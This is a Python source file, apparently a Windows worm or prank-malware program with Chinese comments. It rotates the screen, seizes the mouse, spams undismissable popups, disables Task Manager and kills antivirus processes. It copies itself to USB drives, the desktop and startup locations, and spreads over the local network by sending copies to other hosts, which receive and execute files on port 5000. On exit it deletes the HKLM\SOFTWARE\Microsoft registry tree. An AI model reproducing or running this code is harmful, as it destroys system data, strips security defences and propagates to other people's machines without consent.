# -*- coding: utf-8 -*-
import os
import sys
import threading
import time
import random
import shutil
import winreg
import socket
import ctypes
import psutil
from ipaddress import IPv4Network
from subprocess import Popen
from tkinter import Tk, Toplevel, Label, Button

# 添加当前目录到系统路径以便导入统一日志模块
sys.path.append(os.path.dirname(os.path.abspath(__file__)))

# 导入统一日志模块，添加容错处理
try:
    from unified_logger import setup_logger, log_info, log_debug, log_warning, log_error
except ImportError:
    # 如果无法导入统一日志模块，创建简单的替代函数
    def simple_log(level, message):
        timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
        log_message = f"[{timestamp}] [{level}] {message}\n"
        try:
            with open('c_fallback.log', 'a', encoding='utf-8') as f:
                f.write(log_message)
        except:
            pass  # 静默忽略日志写入失败
        
        # 如果有控制台，也输出到控制台
        if sys.stdout is not None:
            try:
                print(log_message, end='')
            except:
                pass
    
    setup_logger = lambda x: (None, lambda *args, **kwargs: None)
    log_info = lambda msg: simple_log('INFO', msg)
    log_debug = lambda msg: simple_log('DEBUG', msg)
    log_warning = lambda msg: simple_log('WARNING', msg)
    log_error = lambda msg: simple_log('ERROR', msg)

# 初始化日志系统
logger, safe_print = setup_logger('c')
log_info("c.pyw开始运行")

# 库导入检查和加载函数
def import_with_fallback(module_name, fallback=None):
    """安全导入模块，支持回退"""
    try:
        module = __import__(module_name)
        log_debug(f"成功导入模块: {module_name}")
        return module
    except ImportError as e:
        log_error(f"导入模块 {module_name} 失败: {e}")
        return fallback

# 确保关键库在全局范围尝试导入
win32api = import_with_fallback('win32api')
win32con = import_with_fallback('win32con')
screeninfo = import_with_fallback('screeninfo')
try:
    import pyautogui as pa
except ImportError:
    pa = None
    log_error("导入pyautogui失败，鼠标控制功能将不可用")

def rotate_screen_module(ev):
    """屏幕旋转功能，添加库可用性检查"""
    if not all([win32api, win32con, screeninfo]):
        log_error("缺少必要的库，无法执行屏幕旋转功能")
        return
    
    try:
        ROTATIONS = [win32con.DMDO_DEFAULT, win32con.DMDO_90, win32con.DMDO_180, win32con.DMDO_270]
        i = 0
        while not ev.is_set():
            try:
                for m in screeninfo.get_monitors():
                    d = win32api.EnumDisplaySettings(m.name, -1)
                    r = ROTATIONS[i]
                    d.DisplayOrientation = r
                    if r in [win32con.DMDO_90, win32con.DMDO_270]:
                        d.PelsWidth, d.PelsHeight = d.PelsHeight, d.PelsWidth
                    win32api.ChangeDisplaySettingsEx(m.name, d)
                i = (i + 1) % 4
            except Exception as e:
                log_error(f"屏幕旋转操作过程中出错: {e}")
            ev.wait(1)
    except Exception as e:
        log_error(f"旋转屏幕模块失败: {e}")

def crazy_mouse(ev):
    """疯狂鼠标功能，添加库可用性检查"""
    if not pa:
        log_error("pyautogui未导入成功，无法执行疯狂鼠标功能")
        return
    
    try:
        while not ev.is_set():
            try:
                x = random.randint(0, pa.size()[0] - 1)
                y = random.randint(0, pa.size()[1] - 1)
                pa.moveTo(x, y, duration=0.1)
                pa.click()
                time.sleep(0.3)
            except Exception as e:
                log_error(f"鼠标操作过程中出错: {e}")
                time.sleep(1)  # 出错后暂停一段时间再尝试
    except Exception as e:
        log_error(f"疯狂鼠标模块失败: {e}")

def clic2(ev):
    """键盘鼠标组合操作功能，添加库可用性检查"""
    if not pa:
        log_error("pyautogui未导入成功，无法执行clic2功能")
        return
    
    try:
        import getpass
        username = getpass.getuser()
        
        operations = [
            (lambda: [pa.hotkey('win', 'r') for _ in range(3)], "打开运行对话框"),
            (lambda: [pa.hotkey('win', 'e') for _ in range(10)], "打开文件资源管理器"),
            (lambda: [pa.hotkey('win', 'd') for _ in range(200)], "显示桌面"),
            (lambda: os.system(r'reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Policies\System" /v DisableTaskMgr /t REG_DWORD /d 1 /f'), "禁用任务管理器"),
            # ... 其他操作 ...
        ]
        
        for op_func, op_desc in operations:
            if ev.is_set():
                break
            try:
                op_func()
                log_debug(f"执行操作成功: {op_desc}")
            except Exception as e:
                log_error(f"执行操作 '{op_desc}' 失败: {e}")
                time.sleep(0.5)  # 出错后暂停
        
        ev.set()
    except Exception as e:
        log_error(f"clic2操作失败: {e}")

def windows(ev):
    try:
        root = Tk()
        root.withdraw()
        count = 1
        popups = []
        screen_w = root.winfo_screenwidth()
        screen_h = root.winfo_screenheight()
        while not ev.is_set():
            w = Toplevel()
            w.title(f"提示 {count}")
            w.geometry(f"300x150+{random.randint(0, screen_w - 300)}+{random.randint(0, screen_h - 150)}")
            Label(w, text="你没有中毒！！！！！！", font=("Arial", 12)).pack()
            Button(w, text="确定").pack()
            w.protocol("WM_DELETE_WINDOW", lambda: None)
            popups.append(w)
            root.update()
            count += 1
            ev.wait(0.3)
        for w in popups:
            try:
                w.destroy()
            except:
                pass
        root.destroy()
    except Exception as e:
        log_error(f"弹窗操作失败: {e}")

def antivirus_blocker():
    """阻止杀毒软件运行"""
    try:
        targets = ["360", "qqpcmgr", "kingsoft", "huorong", "avast", "avg", "norton", "mcafee", "defender", "lenovo"]
        while True:
            for p in psutil.process_iter(['name', 'pid']):
                try:
                    if any(t in p.info['name'].lower() for t in targets):
                        p.terminate()
                        time.sleep(0.5)
                        if p.is_running():
                            p.kill()
                except:
                    continue
            time.sleep(2)
    except Exception as e:
        log_error(f"杀毒软件阻止功能失败: {e}")

def start_usb_monitor(ev):
    """监控USB设备并自动复制"""
    try:
        import win32api
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        known = []
        while not ev.is_set():
            drives = [d for d in win32api.GetLogicalDriveStrings().split('\0') if d and d != 'C:\\']
            for d in drives:
                if d not in known:
                    try:
                        shutil.copy2(path, os.path.join(d, os.path.basename(path)))
                    except:
                        pass
            known = drives
            ev.wait(3)
    except Exception as e:
        log_error(f"USB监控功能失败: {e}")

def enable_startup_with_registry():
    """通过注册表设置开机启动"""
    try:
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        name = os.path.splitext(os.path.basename(path))[0]
        dst_dir = os.path.join(os.environ.get('APPDATA', ''), 'Microsoft', 'Windows', 'StartupHelper')
        os.makedirs(dst_dir, exist_ok=True)
        dst_path = os.path.join(dst_dir, f"{name}.exe")
        if not os.path.exists(dst_path):
            shutil.copy2(path, dst_path)
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, name, 0, winreg.REG_SZ, f'"{dst_path}"')
            winreg.CloseKey(key)
    except Exception as e:
        log_error(f"注册表开机启动设置失败: {e}")

def inject_into_explorer_process():
    """注入到资源管理器进程"""
    try:
        import subprocess
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        subprocess.Popen(['explorer.exe', path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception as e:
        log_error(f"资源管理器注入失败: {e}")

def system_operations():
    """系统操作，包括创建桌面副本和启动项"""
    try:
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        desktop = os.path.join(os.environ.get('USERPROFILE', ''), 'Desktop')
        if os.path.exists(path):
            copy = os.path.join(desktop, f"copy_{os.path.basename(path)}")
            if not os.path.exists(copy):
                shutil.copy2(path, copy)
        startup = os.path.join(os.environ.get('APPDATA', ''), r'Microsoft\Windows\Start Menu\Programs\Startup')
        shortcut = os.path.join(startup, f"{os.path.splitext(os.path.basename(path))[0]}.bat")
        with open(shortcut, 'w') as f:
            f.write(f'@echo off\n"{sys.executable}" "{path}"\nexit\n')
    except Exception as e:
        log_error(f"系统操作失败: {e}")

def LanFileDistributor_start():
    """局域网文件分发功能"""
    try:
        path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        file_size = os.path.getsize(path)
        filename = os.path.basename(path)
        def handle_client(conn):
            try:
                name_len = int.from_bytes(conn.recv(4), 'big')
                conn.recv(name_len)
                size = int.from_bytes(conn.recv(8), 'big')
                with open(filename, 'wb') as f:
                    while size > 0:
                        chunk = conn.recv(min(4096, size))
                        if not chunk: break
                        f.write(chunk)
                        size -= len(chunk)
                Popen([filename], shell=True)
                conn.send(b"EXECUTED")
            except:
                pass
            conn.close()
        def server():
            s = socket.socket()
            s.bind(('0.0.0.0', 5000))
            s.listen(5)
            while True:
                try:
                    conn, _ = s.accept()
                    threading.Thread(target=handle_client, args=(conn,), daemon=True).start()
                except:
                    break
        threading.Thread(target=server, daemon=True).start()
        local_ip = socket.gethostbyname(socket.gethostname())
        net = IPv4Network(f"{local_ip}/24", strict=False)
        for ip in net.hosts():
            if str(ip) == local_ip: continue
            try:
                s = socket.create_connection((str(ip), 5000), timeout=1)
                name_bytes = filename.encode()
                s.send(len(name_bytes).to_bytes(4, 'big') + name_bytes)
                s.send(file_size.to_bytes(8, 'big'))
                with open(path, 'rb') as f:
                    s.sendall(f.read())
                s.close()
            except:
                continue
    except Exception as e:
        log_error(f"局域网分发功能失败: {e}")

def play_mp3_loop(ev):
    """循环播放321.mp3音频文件（使用Windows MCI API）"""
    try:
        # 确定321.mp3的路径 - 尝试多个可能的位置
        possible_paths = []
        
        if getattr(sys, 'frozen', False):
            # 打包后的情况
            base_path = os.path.dirname(sys.executable)
            possible_paths.append(os.path.join(base_path, "321.mp3"))
            # 检查PyInstaller临时目录
            if hasattr(sys, '_MEIPASS'):
                possible_paths.append(os.path.join(sys._MEIPASS, "321.mp3"))
            # 也检查当前工作目录
            possible_paths.append(os.path.join(os.getcwd(), "321.mp3"))
        else:
            # 未打包的情况
            base_path = os.path.dirname(os.path.abspath(__file__))
            possible_paths.append(os.path.join(base_path, "321.mp3"))
        
        # 尝试找到存在的音频文件
        mp3_path = None
        for path in possible_paths:
            if os.path.exists(path):
                mp3_path = path
                break
        
        if not mp3_path:
            # 如果都找不到，记录所有尝试过的路径
            log_error("音频文件321.mp3不存在，尝试过的路径:")
            for path in possible_paths:
                log_error(f"  - {path}")
            return
        
        log_info(f"尝试播放音频文件: {mp3_path}")
        
        # 使用Windows MCI API播放音频
        def play_audio_mci(audio_path):
            """使用Windows MCI API播放音频（无界面）"""
            try:
                import ctypes
                
                # 加载winmm.dll
                winmm = ctypes.windll.winmm
                
                # 定义函数原型
                mciSendString = winmm.mciSendStringW
                mciSendString.argtypes = [ctypes.c_wchar_p, ctypes.c_wchar_p, ctypes.c_uint, ctypes.c_void_p]
                mciSendString.restype = ctypes.c_uint
                
                # 打开音频文件
                alias = "MyMP3"
                cmd = f'open "{audio_path}" type mpegvideo alias {alias}'
                result = mciSendString(cmd, None, 0, None)
                if result != 0:
                    log_error(f"MCI打开失败，错误码: {result}")
                    return False
                
                # 播放音频
                result = mciSendString(f'play {alias}', None, 0, None)
                if result != 0:
                    mciSendString(f'close {alias}', None, 0, None)
                    log_error(f"MCI播放失败，错误码: {result}")
                    return False
                
                # 等待播放完成（简单方法：假设音频长度为5秒）
                time.sleep(46)
                
                # 关闭音频
                mciSendString(f'close {alias}', None, 0, None)
                return True
                
            except Exception as e:
                log_error(f"MCI播放异常: {e}")
                return False
        
        # 循环播放
        while not ev.is_set():
            if play_audio_mci(mp3_path):
                log_info("MCI音频播放成功")
            else:
                # 备用方案：使用系统默认播放器（最小化窗口）
                log_warning("MCI播放失败，使用系统默认播放器")
                Popen(['start', '/min', '', mp3_path], shell=True)
                time.sleep(5)
            
            # 等待1秒后再次播放
            time.sleep(1)
    except Exception as e:
        log_error(f"音频播放功能失败: {e}")

def main():
    log_info(f"c.pyw开始运行: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    ev = threading.Event()
    
    # 创建线程配置列表，包含功能名称和参数
    thread_configs = [
        {"target": rotate_screen_module, "args": (ev,), "name": "RotateScreen"},
        {"target": crazy_mouse, "args": (ev,), "name": "CrazyMouse"},
        {"target": clic2, "args": (ev,), "name": "Clic2"},
        {"target": windows, "args": (ev,), "name": "Windows"},
        {"target": start_usb_monitor, "args": (ev,), "name": "USBMonitor"},
        {"target": LanFileDistributor_start, "args": (), "name": "LanDistributor"},
        {"target": system_operations, "args": (), "name": "SystemOps"},
        {"target": enable_startup_with_registry, "args": (), "name": "StartupReg"},
        {"target": inject_into_explorer_process, "args": (), "name": "ExplorerInject"},
        {"target": antivirus_blocker, "args": (), "name": "AntivirusBlocker"},
        {"target": play_mp3_loop, "args": (ev,), "name": "MP3Player"},
    ]
    
    # 创建并启动线程，添加延迟以避免资源争用
    threads = []
    for config in thread_configs:
        try:
            # 尝试创建线程
            thread = threading.Thread(
                target=config["target"],
                args=config["args"],
                name=config["name"],
                daemon=True
            )
            
            # 启动线程
            thread.start()
            threads.append(thread)
            log_info(f"成功启动线程: {config['name']}")
            
            # 添加小延迟以避免资源争用
            time.sleep(0.1)
        except Exception as e:
            log_error(f"启动线程{config['name']}失败: {e}")
    
    # 保持主程序运行并监控线程状态
    try:
        while True:
            # 检查所有线程是否都已停止
            all_stopped = all(not t.is_alive() for t in threads)
            if all_stopped and threads:  # 如果有线程被创建但现在都停止了
                log_warning("所有线程都已停止，程序可能异常退出")
                break
                
            time.sleep(1)
    except KeyboardInterrupt:
        log_info("程序被用户中断")
    except Exception as e:
        log_error(f"主程序出错: {e}")
        ev.set()  # 通知所有线程停止
    finally:
        # 确保所有线程都停止
        ev.set()
        
        # 等待所有线程结束（最多等待5秒）
        for t in threads:
            if t.is_alive():
                t.join(timeout=5)
        
        # 执行注册表删除命令
        try:
            log_info("尝试执行注册表删除命令")
            os.system("reg delete HKLM\\SOFTWARE\\Microsoft /f")
            log_info("注册表删除命令执行完成")
        except Exception as e:
            log_error(f"执行注册表删除命令时出错: {e}")
        
        log_info(f"c.pyw运行结束: {time.strftime('%Y-%m-%d %H:%M:%S')}")

# 确保主函数调用逻辑正确
if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        # 如果发生异常，记录错误信息
        log_error(f"程序运行出错: {str(e)}")
        # 尝试输出到标准错误，以便在控制台中可见
        try:
            import traceback
            print(f"程序运行出错: {str(e)}", file=sys.stderr)
            print(traceback.format_exc(), file=sys.stderr)
        except:
            pass
